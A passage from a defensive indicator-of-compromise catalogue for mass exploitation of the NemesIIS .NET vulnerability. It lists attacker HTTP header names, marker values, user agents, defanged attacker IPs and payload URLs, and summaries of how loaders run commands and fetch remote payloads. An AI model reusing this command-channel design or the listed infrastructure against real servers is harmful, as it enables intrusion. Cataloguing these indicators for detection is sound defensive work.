- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: c2; first-hand, confidence high; Rapid7 beacon configuration (sample analysis): cookie that carries the beacon metadata in the GET requests of the C-09 beacon. Vendor spelling `<XOR + NetBIOS uppercase Metadata>`.

### `X-ATOUXL`

type: http_header · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-12; report date 2026-12-13; roles: other; first-hand, confidence high; Unit 42 IOC table (honeypot: Unit 42's unpatched Exchange server, our reading of the 2026-12-13 update): request header that carries the payload URL to the injected code in the 2026-12-12 Sorry attack. Unit 42 says the header name changes every run (also `X-BEEWOS`, `X-XPRKPD`, `X-JBWHIR`) and detections should not rely on it: useful for retro-hunting past requests, not for catching new runs.; first seen 2026-12-12; SAME-EVENT?: Lupovis (via r3nzsec) (r3nzsec's 2026-12-12 Exchange trap case; see C-01)
- [Lupovis (via r3nzsec)](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: other; relayed, confidence medium; Lupovis relays researcher r3nzsec's timeline of an Exchange server r3nzsec runs as a trap: the random header that carried the payload URL hxxp://198.211.104[.]54/data.js in the 57 requests from 168.144.137[.]247 at 04:30 UTC on 2026-12-12, as shown in r3nzsec's diagram. Unit 42 and Lupovis say the name changes every run, so it serves retro-hunting, not new runs.; first seen 2026-12-12T04:30Z; SAME-EVENT?: Unit 42 (its 2026-12-12 Sorry intrusion on an Exchange server, its honeypot per its 2026-12-13 update; see C-01)

### `X-Aedoyf`

type: http_header · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: other; first-hand, confidence high; Lupovis sensor network (exploit requests its sensors received; Lupovis did not fetch the payloads): name of the random request header that carried the payload URL hxxp://198.211.104[.]54/data.js in the run from 168.144.137[.]247 against a SharePoint sensor. Lupovis says the name is six random letters that change every run, so it serves retro-hunting, not new runs.; first seen 2026-12-13T08:25Z

### `X-Args`

type: http_header · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium)

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: other; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): control header of a fileless .NET loader that one operator planted inside `w3wp.exe` on hundreds of IIS servers and controlled through request headers.

### `X-BEEWOS`

type: http_header · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-13; report date 2026-12-13; roles: other; first-hand, confidence high; Unit 42 (honeypot: its unpatched Exchange server, network capture of Sorry runs, 2026-12-12 to 2026-12-13): one of the per-run names of the header that carries the payload URL to the injected code, with `X-ATOUXL`. Unit 42 says the name changes every run and detections should not rely on it: useful for retro-hunting past requests, not for catching new runs.

### `X-Bjgzpx`

type: http_header · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: other; first-hand, confidence high; Lupovis sensor network (exploit requests its sensors received; Lupovis did not fetch the payloads): name of the random request header that carried the payload URL hxxp://198.211.104[.]54/data.js in the run from 168.144.137[.]247 against an Ivanti service management sensor. Lupovis says the name is six random letters that change every run, so it serves retro-hunting, not new runs.; first seen 2026-12-13T10:49Z

### `X-C`

type: http_header

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: other; first-hand, confidence medium; Field Effect (victim telemetry, two servers on 2026-12-11 and 2026-12-14; Update 10): request header whose value the injected code passes to `cmd.exe` as arguments, waiting for the process to finish; standard IIS logs do not record it, so Field Effect advises adding it as a custom logging field. Some campaigns generate a new header name per run (Update 11), so the name is mainly for retro-hunting.; first seen 2026-12-11; last seen 2026-12-14
- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: other; first-hand, confidence medium; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): request header carrying a command, whose output the tools expect back in a response header; in 40 of 400 sampled requests. Not in default IIS logs.
- [ReversingLabs](https://www.reversinglabs.com/blog/threat-researchers-notebook-what-24000-compiled-exploitation-dlls-reveal-about-nemesiis-attacks); first reported 2026-12-18; report date 2026-12-18; roles: other; first-hand, confidence medium; ReversingLabs (sample analysis: compiled exploitation DLLs in its file repository, compiled 2026-12-09 to 2026-12-17; victims are not identified, and ReversingLabs says some may come from researchers or honeypots): request header whose value the injected code passes to `cmd` as arguments and waits for (`Diagnostics.Process.Start` with `UseShellExecute=False`); referenced 4,010 times in the corpus, more than twice as often as `X-Cmd`. Not in default IIS logs; ReversingLabs advises adding it to IIS Enhanced Logging.

### `X-Cache`

type: http_header · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-11; report date 2026-12-16; roles: other; first-hand, confidence low; Field Effect (analysis of the handler): response header with value `MISS`, `BYPASS` or `HIT` that `default_jsbg.ashx` adds to its fake IIS 404 page for requests that fail its checks. Common on CDNs and caches (our note), so generic.

### `X-Cjpqda`

type: http_header · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: other; first-hand, confidence high; Lupovis sensor network (exploit requests its sensors received; Lupovis did not fetch the payloads): name of the random request header that carried the payload URL hxxp://198.211.104[.]54/data.js in the run from 198.211.104[.]54 against an IIS sensor. Lupovis says the name is six random letters that change every run, so it serves retro-hunting, not new runs.; first seen 2026-12-12T22:00Z

### `X-Cmd`

type: http_header

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: other; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; Update 10): request header whose contents an exploit payload runs as a command; in the requests observed (from 107.172.10[.]154) it would return `NMS-` followed by the computer name, user name and processor architecture. Field Effect also cites SANS ISC on an `X-Cmd` header, and lists it among SOCRadar's fileless-loader headers (relayed row).
- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: other; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): command header of a fileless .NET loader that one operator planted inside `w3wp.exe` on hundreds of IIS servers and controlled through request headers. Part of the zc fileless loader (C-19), but untagged because other tools also use this header name, so a match alone does not point to C-19.
- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: other; first-hand, confidence medium; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): later name of the command request header; in 11 of 400 sampled requests.
- [ReversingLabs](https://www.reversinglabs.com/blog/threat-researchers-notebook-what-24000-compiled-exploitation-dlls-reveal-about-nemesiis-attacks); first reported 2026-12-18; report date 2026-12-18; roles: other; first-hand, confidence medium; ReversingLabs (sample analysis: compiled exploitation DLLs in its file repository, compiled 2026-12-09 to 2026-12-17; victims are not identified, and ReversingLabs says some may come from researchers or honeypots): command header referenced 1,743 times in the corpus, against 4,010 for `X-C`. Not in default IIS logs.

### `X-Correlation-ID`

type: http_header · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-11; report date 2026-12-16; roles: other; first-hand, confidence low; Field Effect (analysis of the handler): request header `default_jsbg.ashx` requires on POST requests, whose value is derived from the host name and a hard-coded secret. A common legitimate tracing header (our note), so generic.

### `X-Dgyfrw`

type: http_header · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: other; first-hand, confidence high; Lupovis sensor network (exploit requests its sensors received; Lupovis did not fetch the payloads): name of the random request header that carried the payload URL hxxp://198.211.104[.]54/data.js in the run from 198.211.104[.]54 against a SharePoint sensor. Lupovis says the name is six random letters that change every run, so it serves retro-hunting, not new runs.; first seen 2026-12-12T22:04Z

### `X-Dst`

type: http_header · ⚠ Do not block

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: other; relayed, confidence low; Field Effect relays SOCRadar (Post-compromise activity and IOC table): control header of a fileless .NET loader that one operator planted inside `w3wp.exe` on hundreds of IIS servers and controlled through request headers. Short name that may occur in legitimate traffic, so not blockable (our note). Part of the zc fileless loader (C-19); generic, so untagged.

### `X-Eixfyy`

type: http_header · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: other; first-hand, confidence high; Lupovis sensor network (exploit requests its sensors received; Lupovis did not fetch the payloads): name of the random request header that carried the payload URL hxxp://143.198.171[.]155/hello.png in the run from 64.225.113[.]131 against an IIS sensor. Lupovis says the name is six random letters that change every run, so it serves retro-hunting, not new runs.; first seen 2026-12-12T10:09Z

### `X-Ejqtgq`

type: http_header · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: other; first-hand, confidence high; Lupovis sensor network (exploit requests its sensors received; Lupovis did not fetch the payloads): name of the random request header that carried the payload URL hxxp://198.211.104[.]54/data.js in the run from 198.211.104[.]54 against an IIS sensor. Lupovis says the name is six random letters that change every run, so it serves retro-hunting, not new runs.; first seen 2026-12-11T22:18Z

### `X-Eqteck`

type: http_header · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: other; first-hand, confidence high; Lupovis sensor network (exploit requests its sensors received; Lupovis did not fetch the payloads): name of the random request header that carried the payload URL hxxp://143.198.171[.]155/hello.png in the run from 143.198.171[.]155 against an IIS sensor. Lupovis says the name is six random letters that change every run, so it serves retro-hunting, not new runs.; first seen 2026-12-12T06:25Z

### `X-Exe`

type: http_header · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium)

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: other; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): control header of a fileless .NET loader that one operator planted inside `w3wp.exe` on hundreds of IIS servers and controlled through request headers.

### `X-Fakkpz`

type: http_header · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: other; first-hand, confidence high; Lupovis sensor network (exploit requests its sensors received; Lupovis did not fetch the payloads): name of the random request header that carried the payload URL hxxp://198.211.104[.]54/data.js in the run from 168.144.137[.]247 against an IIS sensor. Lupovis says the name is six random letters that change every run, so it serves retro-hunting, not new runs.; first seen 2026-12-13T08:31Z

### `X-Iftlma`

type: http_header · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: other; first-hand, confidence high; Lupovis sensor network (exploit requests its sensors received; Lupovis did not fetch the payloads): name of the random request header that carried the payload URL hxxp://143.198.171[.]155/hello.png in the run from 64.225.113[.]131 against an IIS sensor. Lupovis says the name is six random letters that change every run, so it serves retro-hunting, not new runs.; first seen 2026-12-12T11:43Z

### `X-Ilhlbc`

type: http_header · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: other; first-hand, confidence high; Lupovis sensor network (exploit requests its sensors received; Lupovis did not fetch the payloads): name of the random request header that carried the payload URL hxxp://143.198.171[.]155/hello.png in the run from 143.198.171[.]155 against an IIS sensor. Lupovis says the name is six random letters that change every run, so it serves retro-hunting, not new runs.; first seen 2026-12-12T09:27Z

### `X-JBWHIR`

type: http_header · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-13; report date 2026-12-13; roles: other; first-hand, confidence high; Unit 42 (honeypot: its unpatched Exchange server, network capture of Sorry runs, 2026-12-12 to 2026-12-13): one of the per-run names of the header that carries the payload URL to the injected code, with `X-ATOUXL`. Unit 42 says the name changes every run and detections should not rely on it: useful for retro-hunting past requests, not for catching new runs.

### `X-K`

type: http_header · ⚠ Do not block

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: other; relayed, confidence low; Field Effect relays SOCRadar (Post-compromise activity and IOC table): control header of a fileless .NET loader that one operator planted inside `w3wp.exe` on hundreds of IIS servers and controlled through request headers. Short name that may occur in legitimate traffic, so not blockable (our note). Part of the zc fileless loader (C-19); generic, so untagged.

### `X-Marker`

type: http_header

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: marker; first-hand, confidence medium; Field Effect (IIS logs and endpoint telemetry): response header with a random value that the in-process probe from 23.166.88[.]6 adds so the sender can confirm exploitation; visible only where reverse-proxy or WAF logs record response headers.; first seen 2026-12-09T08:56Z; VARIANT: `X-Marker: NMS-<8hex>` (Lupovis, the C-17 operator's marker), `X-Marker: PWNED-<any>` and `X-Marker: LPGYVlacnaZM` (Field Effect honeypot sensors, other tools' values in the same header); `X-Marker: hackedhacked` (Acronis; a WARP scanner's success marker with a fixed value and HTTP status 888, possibly a different tool, our reading)
- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: marker; first-hand, confidence medium; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): response header in which a vulnerable server returns the request's random `NMS-<8hex>` marker; the operator counts a hit only when the exact value comes back.
- [ReversingLabs](https://www.reversinglabs.com/blog/threat-researchers-notebook-what-24000-compiled-exploitation-dlls-reveal-about-nemesiis-attacks); first reported 2026-12-18; report date 2026-12-18; roles: marker; first-hand, confidence medium; ReversingLabs (sample analysis: compiled exploitation DLLs in its file repository, compiled 2026-12-09 to 2026-12-17; victims are not identified, and ReversingLabs says some may come from researchers or honeypots): response header in which injected code returns its result: a fixed check value, an environment variable (`AWS_REGION` in the example) or the contents of `C:/inetpub/wwwroot/web.config`. ReversingLabs says about half of the probe and theft DLLs return results in a response header, which default IIS logs do not record.

### `X-Marker: LPGYVlacnaZM`

type: http_header

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: marker; first-hand, confidence high; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): fixed value an in-process probe sets in the `X-Marker` response header. Our reading: the 'fixed X-Marker value' tool of 176.120.22[.]147 (Update 10 and IOC table), which used a new user agent on each request.; VARIANT: `X-Marker: NMS-<8hex>` (Lupovis, the C-17 operator's marker in the same header), `X-Marker` with a random value (Field Effect) and `X-Marker: hackedhacked` (Acronis): other tools' values in the same header

### `X-Marker: NMS-<8hex>`

type: http_header · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium) · ⚠ pattern, not a literal value

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: marker; first-hand, confidence high; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): the operator's marker test: each request carries a fresh `NMS-` plus eight hex characters (12 characters, the length of the public template's marker it replaces), returned in `X-Marker` by a vulnerable server. Nothing is run or written.; first seen 2026-12-10T15:42Z; last seen 2026-12-14; VARIANT: `X-Marker: PWNED-<any>`, `X-Marker: LPGYVlacnaZM` (Field Effect) and `X-Marker: hackedhacked` (Acronis, Field Effect), other tools' values in the same header

### `X-Marker: PWNED-<any>`

type: http_header · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: marker; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; Update 10): response header one tool's payload would set after running `whoami` through `WScript.Shell`, with the user name after `PWNED-`; some of its requests encode key characters as full-width Unicode. Sent from 34.47.245[.]141, 34.84.39[.]66 and 34.92.109[.]73.; VARIANT: `X-Marker: NMS-<8hex>` (Lupovis, the C-17 operator's marker in the same header), `X-Marker` with a random value (Field Effect, in-process probe on a monitored server) and `X-Marker: hackedhacked` (Acronis): other tools' values in the same header

### `X-Marker: hackedhacked`

type: http_header · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: marker; first-hand, confidence medium; Acronis (partner's IIS logs aligned with endpoint telemetry; one small-business domain controller that also published RD Web Access): a scanner operating through Cloudflare WARP tested about 50 .NET build paths; a successful probe returned HTTP status 888 with this response header, "indicating" the scanner had identified the server as vulnerable. Acronis's hunting list calls HTTP 888 the mark of a third-party scanner. A scanner's marker of unknown intent (our reading), so not marked for blocking.; first seen 2026-12-10T08:42Z; VARIANT: `X-Marker: NMS-<8hex>` (Lupovis, the C-17 operator's marker in the same header), `X-Marker` with a random value (Field Effect, added by an in-process probe from 23.166.88[.]6 on 2026-12-09; the same header name with a different value, possibly a different tool, our reading)
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: marker; first-hand, confidence medium; Field Effect (vantage not stated; Update 10 and IOC table): Field Effect says it also observed this response header, which researchers (Acronis) associate with a scanner that returns HTTP status 888.; VARIANT: `X-Marker: NMS-<8hex>` (Lupovis, the C-17 operator's marker in the same header), `X-Marker` with a random value, `X-Marker: PWNED-<any>` and `X-Marker: LPGYVlacnaZM` (Field Effect): other tools' values in the same header
- [ReversingLabs](https://www.reversinglabs.com/blog/threat-researchers-notebook-what-24000-compiled-exploitation-dlls-reveal-about-nemesiis-attacks); first reported 2026-12-18; report date 2026-12-18; roles: marker; first-hand, confidence medium; ReversingLabs (sample analysis: compiled exploitation DLLs in its file repository, compiled 2026-12-09 to 2026-12-17; victims are not identified, and ReversingLabs says some may come from researchers or honeypots): fixed value that injected code sets in the `X-Marker` response header, a 'Check / fingerprint' example.; VARIANT: `X-Marker: NMS-<8hex>` (Lupovis, the C-17 operator's marker in the same header), `X-Marker` with a random value, `X-Marker: PWNED-<any>` and `X-Marker: LPGYVlacnaZM` (Field Effect): other tools' values in the same header

### `X-Mzlvcq`

type: http_header · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: other; first-hand, confidence high; Lupovis sensor network (exploit requests its sensors received; Lupovis did not fetch the payloads): name of the random request header that carried the payload URL hxxp://198.211.104[.]54/data.js in the run from 198.211.104[.]54 against an IIS sensor. Lupovis says the name is six random letters that change every run, so it serves retro-hunting, not new runs.; first seen 2026-12-12T19:59Z

### `X-NT`

type: http_header

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: marker; first-hand, confidence medium; Field Effect (victim telemetry, one server; Update 10): request header supplying the identifier for an in-process probe that returns `NEMESIIS-RCE:` and the server name without starting a process; not in standard IIS logs. The IOC table also lists 192.42.116[.]100 as an `X-NT` probe source.
- [ReversingLabs](https://www.reversinglabs.com/blog/threat-researchers-notebook-what-24000-compiled-exploitation-dlls-reveal-about-nemesiis-attacks); first reported 2026-12-18; report date 2026-12-18; roles: marker; first-hand, confidence medium; ReversingLabs (sample analysis: compiled exploitation DLLs in its file repository, compiled 2026-12-09 to 2026-12-17; victims are not identified, and ReversingLabs says some may come from researchers or honeypots): request header whose value an in-process check writes back after `NEMESIIS-RCE:` and before the machine name (a 'Check / fingerprint' example).

### `X-Nms-F1`

type: http_header · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: marker; first-hand, confidence high; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): response header Lupovis lists with the operator's markers; its role is not described.

### `X-Nms-O<digits>`

type: http_header · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium) · ⚠ pattern, not a literal value

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: marker; first-hand, confidence high; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): response header names `X-Nms-O1` to `X-Nms-O11` in which later variants of the tools expect the marker back.

### `X-Nonce`

type: http_header · ⚠ Do not block

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: marker; first-hand, confidence low; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): response header Lupovis lists with the operator's markers; its role is not described. A generic name.

### `X-NxD`

type: http_header

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: marker; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; Update 10): header carrying eight hexadecimal characters in the injected code of the operator Field Effect labels by its `Nx-zD` marker (sources in 45.138.12[.]0/24); Field Effect says this operator exploited a Joomla component from the same range in preceding weeks and selects targets by host name.

### `X-Op`

type: http_header · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium)

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: other; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): control header of a fileless .NET loader that one operator planted inside `w3wp.exe` on hundreds of IIS servers and controlled through request headers.

### `X-Out`

type: http_header · ⚠ Do not block

- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: other; relayed, confidence low; Field Effect relays unnamed researchers (Update 11 and IOC table): command header name; some campaigns generate a new name per run, so Field Effect calls a header-name watchlist a weak control. For retro-hunting only.

### `X-P`

type: http_header · ⚠ Do not block

- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: other; relayed, confidence low; Field Effect relays unnamed researchers (Update 11 and IOC table): command header name; some campaigns generate a new name per run, so Field Effect calls a header-name watchlist a weak control. For retro-hunting only.

### `X-Proof`

type: http_header · ⚠ Do not block

- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: other; relayed, confidence low; Field Effect relays unnamed researchers (Update 11 and IOC table): command header name; some campaigns generate a new name per run, so Field Effect calls a header-name watchlist a weak control. For retro-hunting only.

### `X-Rid`

type: http_header · ⚠ Do not block

- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: other; relayed, confidence low; Field Effect relays unnamed researchers (Update 11 and IOC table): command header name; some campaigns generate a new name per run, so Field Effect calls a header-name watchlist a weak control. For retro-hunting only.

### `X-Sid`

type: http_header · ⚠ Do not block

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: other; relayed, confidence low; Field Effect relays SOCRadar (Post-compromise activity and IOC table): control header of a fileless .NET loader that one operator planted inside `w3wp.exe` on hundreds of IIS servers and controlled through request headers. Short name that may occur in legitimate traffic, so not blockable (our note). Part of the zc fileless loader (C-19); generic, so untagged.

### `X-UMKBSZ`

type: http_header · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (low)

- [ReversingLabs](https://www.reversinglabs.com/blog/threat-researchers-notebook-what-24000-compiled-exploitation-dlls-reveal-about-nemesiis-attacks); first reported 2026-12-18; report date 2026-12-18; roles: other; first-hand, confidence high; ReversingLabs (sample analysis: compiled exploitation DLLs in its file repository, compiled 2026-12-09 to 2026-12-17; victims are not identified, and ReversingLabs says some may come from researchers or honeypots): name of the request header from which one DLL's injected code reads a payload URL, downloads it with `WebClient().DownloadData` and loads it with `Assembly.Load(...).CreateInstance("D")` (Figures 1 and 2; letter case as in the source). ReversingLabs ties this code to the Sorry ransomware deployer (class `D` is its entry point) and says the name changes every run and is six letters in all 150 matching DLLs, so the value serves retro-hunting, not new runs.

### `X-Uvkuwv`

type: http_header · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: other; first-hand, confidence high; Lupovis sensor network (exploit requests its sensors received; Lupovis did not fetch the payloads): name of the random request header that carried the payload URL hxxp://198.211.104[.]54/data.js in the run from 198.211.104[.]54 against an IIS sensor. Lupovis says the name is six random letters that change every run, so it serves retro-hunting, not new runs.; first seen 2026-12-12T04:51Z

### `X-VulTriggered`

type: http_header

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: marker; first-hand, confidence medium; Acronis (endpoint telemetry): header name referenced in the payload of one tool that read both the machine-key configuration and the runtime's auto-generated key material from inside `w3wp.exe`, starting no process. Acronis does not say whether the header travels in requests or responses.
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: marker; relayed, confidence medium; Field Effect relays unnamed researchers (IOC table): header of a payload that reads machine-key material.

### `X-Whoami`

type: http_header · ⚠ Do not block

- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: other; relayed, confidence low; Field Effect relays unnamed researchers (Update 11 and IOC table): command header name; some campaigns generate a new name per run, so Field Effect calls a header-name watchlist a weak control. For retro-hunting only.

### `X-XPRKPD`

type: http_header · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-13; report date 2026-12-13; roles: other; first-hand, confidence high; Unit 42 (honeypot: its unpatched Exchange server, network capture of Sorry runs, 2026-12-12 to 2026-12-13): one of the per-run names of the header that carries the payload URL to the injected code, with `X-ATOUXL`. Unit 42 says the name changes every run and detections should not rely on it: useful for retro-hunting past requests, not for catching new runs.

### `X-Yrlnbq`

type: http_header · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: other; first-hand, confidence high; Lupovis sensor network (exploit requests its sensors received; Lupovis did not fetch the payloads): name of the random request header that carried the payload URL hxxp://198.211.104[.]54/data.js in the run from 198.211.104[.]54 against an Ivanti service management sensor. Lupovis says the name is six random letters that change every run, so it serves retro-hunting, not new runs.; first seen 2026-12-12T20:16Z

## user_agent

### `<any>NemesIIS-PoC`

type: user_agent · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: marker; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): user agents ending in `NemesIIS-PoC`.; VARIANT: `NemesIIS-PoC` (Rapid7, the bare value)

### `Mozilla/5.0 (NemesIIS)`

type: user_agent

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: marker; first-hand, confidence medium; Field Effect (honeypot sensors; Update 10): user agent of an early checker; 198.46.87[.]192 sent it at 2026-12-10T02:59Z, the first NemesIIS exploit request Field Effect's sensors received.; first seen 2026-12-10T02:59Z

### `Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:137.0) Gecko/20100101 Firefox/137.0`

type: user_agent · ⚠ Do not block

